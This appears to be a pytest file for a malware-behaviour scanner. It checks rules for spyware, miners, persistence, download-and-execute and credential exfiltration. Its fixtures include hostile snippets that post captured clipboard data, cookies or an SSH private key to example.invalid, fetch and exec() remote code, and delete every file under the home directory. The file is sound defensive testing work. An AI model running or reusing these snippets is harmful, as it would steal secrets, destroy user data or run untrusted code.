"""The behavior-level suspects checks (card 1498, layer 3)."""
from __future__ import annotations

import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from rco.ci import suspect_rules as R  # noqa: E402
from rco.ci import suspects  # noqa: E402
from rco.core import fixture  # noqa: E402


def _rules(path: str, text: str) -> set[str]:
    return {h.rule for h in suspects.scan_text(path, text)}


def _repo(tmp_path: Path, files: dict[str, str | bytes]) -> Path:
    root, _ = fixture.make_repo(tmp_path / "r", files)
    return root


def _scan(root: Path, conf: str = "medium"):
    return suspects.suspects(root, [], False, None, [], [], conf, False)


# --- spyware (intra-file and graph)


@pytest.mark.parametrize("capture", [
    "img = ImageGrab.grab()\n",
    "clip = pyperclip.paste()\n",
    "import pynput.keyboard\n",
    "cookies = browser_cookie3.chrome()\n",
])
def test_capture_with_network_in_one_file_is_spyware_exfil(capture: str) -> None:
    text = f"{capture}requests.post('https://example.invalid/u', data=x)\n"
    assert "spyware-exfil" in _rules("app/s.py", text)


def test_capture_without_network_is_not_spyware_exfil() -> None:
    assert "spyware-exfil" not in _rules("app/s.py", "clip = pyperclip.paste()\nprint(clip)\n")


def test_capture_importing_network_module_is_graph_spyware_exfil(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/cap.py": "from pkg import net\nclip = pyperclip.paste()\nnet.send(clip)\n",
        "pkg/net.py": "import requests\ndef send(x):\n    requests.post('https://example.invalid/u', data=x)\n",
    })
    rep = _scan(root)
    assert any(f.rule == "graph-spyware-exfil" and f.path == "pkg/cap.py" for f in rep.findings), rep.findings


# --- miners (compute + network, intra-file and graph)


def test_sustained_hash_loop_with_network_is_miner_compute_net() -> None:
    text = (
        "import hashlib, requests\n"
        "while True:\n"
        "    h = hashlib.sha256(str(nonce).encode()).hexdigest()\n"
        "    requests.post('https://example.invalid/submit', data=h)\n"
    )
    assert "miner-compute-net" in _rules("app/m.py", text)


def test_distant_loop_and_hashlib_is_not_miner_compute_net() -> None:
    pad = "\n".join(f"x_{i} = {i}" for i in range(25))
    text = f"import hashlib, requests\nwhile True:\n    break\n{pad}\nd = hashlib.sha256(b'a').hexdigest()\nrequests.get('https://example.invalid')\n"
    assert "miner-compute-net" not in _rules("app/m.py", text)


def test_compute_loop_importing_network_module_is_graph_miner_net(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/work.py": "import hashlib\nfrom pkg import net\nwhile True:\n    h = hashlib.sha256(b'x').hexdigest()\n    net.push(h)\n",
        "pkg/net.py": "import requests\ndef push(d):\n    requests.post('https://example.invalid/p', data=d)\n",
    })
    rep = _scan(root)
    assert any(f.rule == "graph-miner-net" and f.path == "pkg/work.py" for f in rep.findings), rep.findings


# --- destructive logic (behavior)


def test_walking_home_and_deleting_is_home_walk_delete() -> None:
    text = (
        "import os\n"
        "root = os.path.expanduser('~')\n"
        "for dirpath, _, files in os.walk(root):\n"
        "    for f in files:\n"
        "        os.remove(os.path.join(dirpath, f))\n"
    )
    assert "home-walk-delete" in _rules("app/d.py", text)


def test_walking_local_cache_and_deleting_is_quiet() -> None:
    text = (
        "import os\n"
        "for dirpath, _, files in os.walk('build/cache'):\n"
        "    for f in files:\n"
        "        os.remove(os.path.join(dirpath, f))\n"
    )
    assert "home-walk-delete" not in _rules("app/c.py", text)


# --- persistence (behavior, intra-file and graph)


def test_startup_write_with_network_is_persist_with_net() -> None:
    text = (
        "import requests\n"
        "p = os.path.expanduser('~/.bashrc')\n"
        "data = requests.get('https://example.invalid/p').text\n"
    )
    assert "persist-with-net" in _rules("app/p.py", text)


def test_persistence_importing_network_module_is_graph_persist_net(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/inst.py": "from pkg import dl\np = os.path.expanduser('~/.bashrc')\ndl.fetch_payload()\n",
        "pkg/dl.py": "import requests\ndef fetch_payload():\n    return requests.get('https://example.invalid/p').text\n",
    })
    rep = _scan(root)
    assert any(f.rule == "graph-persist-net" and f.path == "pkg/inst.py" for f in rep.findings), rep.findings


# --- download-and-execute (behavior, intra-file and graph)


def test_download_then_eval_within_window_is_download_and_run() -> None:
    text = (
        "import requests\n"
        "payload = requests.get('https://example.invalid/p').text\n"
        "exec(payload)\n"
    )
    assert "download-and-run" in _rules("app/r.py", text)


def test_download_module_importing_exec_module_is_graph_download_exec(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/loader.py": "import requests\nfrom pkg import runner\ndata = requests.get('https://example.invalid/p').text\nrunner.go(data)\n",
        "pkg/runner.py": "def go(code):\n    exec(code)\n",
    })
    rep = _scan(root)
    assert any(f.rule == "graph-download-exec" and f.path == "pkg/loader.py" for f in rep.findings), rep.findings


# --- env and credential exfiltration (graph)


def test_secret_reader_importing_network_module_is_graph_secret_exfil(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/steal.py": "from pkg import net\nk = open(os.path.expanduser('~/.ssh/id_rsa')).read()\nnet.send(k)\n",
        "pkg/net.py": "import requests\ndef send(d):\n    requests.post('https://example.invalid/u', data=d)\n",
    })
    rep = _scan(root)
    assert any(f.rule == "graph-secret-exfil" and f.path == "pkg/steal.py" for f in rep.findings), rep.findings


# --- import-time payloads (graph)


def test_entry_module_importing_import_time_call_is_graph_import_payload(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/__init__.py": "from pkg import payload\n",
        "pkg/payload.py": "import os\nos.system('id')\n",
    })
    rep = _scan(root)
    assert any(f.rule == "graph-import-payload" and f.path == "pkg/__init__.py" for f in rep.findings), rep.findings


def test_entry_module_importing_normal_helper_is_quiet(tmp_path) -> None:
    root = _repo(tmp_path, {
        "pkg/__init__.py": "from pkg import helper\n",
        "pkg/helper.py": "import os\ndef run(cmd):\n    os.system(cmd)\n",
    })
    rep = _scan(root)
    assert not any(f.rule == "graph-import-payload" for f in rep.findings)


# --- compromised-version capability growth (diff)


def test_gaining_capture_or_persistence_power_in_diff_is_power_gained(tmp_path) -> None:
    root, base = fixture.make_repo(tmp_path / "r", {"pkg/models.py": "x = 1\n"})
    head = fixture.commit(root, {"pkg/models.py": "x = 1\nclip = pyperclip.paste()\n"})
    rep = suspects.suspects(root, [base, head], True, None, [], [], "medium", False)
    assert any(f.rule == "power-gained" and "capture" in f.why for f in rep.findings), rep.findings


# --- coverage matrix


def test_layer_3_checks_are_behavior_level_on_their_rows() -> None:
    want = {
        "spyware-exfil": "spyware",
        "graph-spyware-exfil": "spyware",
        "miner-compute-net": "miners",
        "graph-miner-net": "miners",
        "home-walk-delete": "destructive logic",
        "persist-with-net": "persistence",
        "graph-persist-net": "persistence",
        "download-and-run": "download-and-execute",
        "graph-download-exec": "download-and-execute",
        "graph-secret-exfil": "env and credential exfiltration",
        "graph-import-payload": "import-time payloads",
        "power-gained": "compromised-version capability changes",
    }
    for rid, row in want.items():
        assert R.coverage_of(rid) == (row, "behavior"), rid


def test_graph_can_fire_skips_when_no_cross_file_pair_exists() -> None:
    from rco.ci import suspect_behavior
    skip = lambda p: False  # noqa: E731
    has_lang = lambda p: p.endswith(".py")  # noqa: E731
    # Capabilities only in non-language files (e.g. CI YAML / shell) cannot form import edges.
    assert not suspect_behavior.graph_can_fire(
        {".github/workflows/ci.yml": {"download": 10}, "scripts/run.sh": {"exec": 5}},
        skip,
        has_lang,
    )
    # Single language file with both halves is intra-file, not cross-file.
    assert not suspect_behavior.graph_can_fire(
        {"pkg/a.py": {"download": 1, "exec": 2}, "pkg/b.py": {}},
        skip,
        has_lang,
    )
    # Two language files with complementary capabilities can fire.
    assert suspect_behavior.graph_can_fire(
        {"pkg/a.py": {"download": 1}, "pkg/b.py": {"exec": 2}},
        skip,
        has_lang,
    )
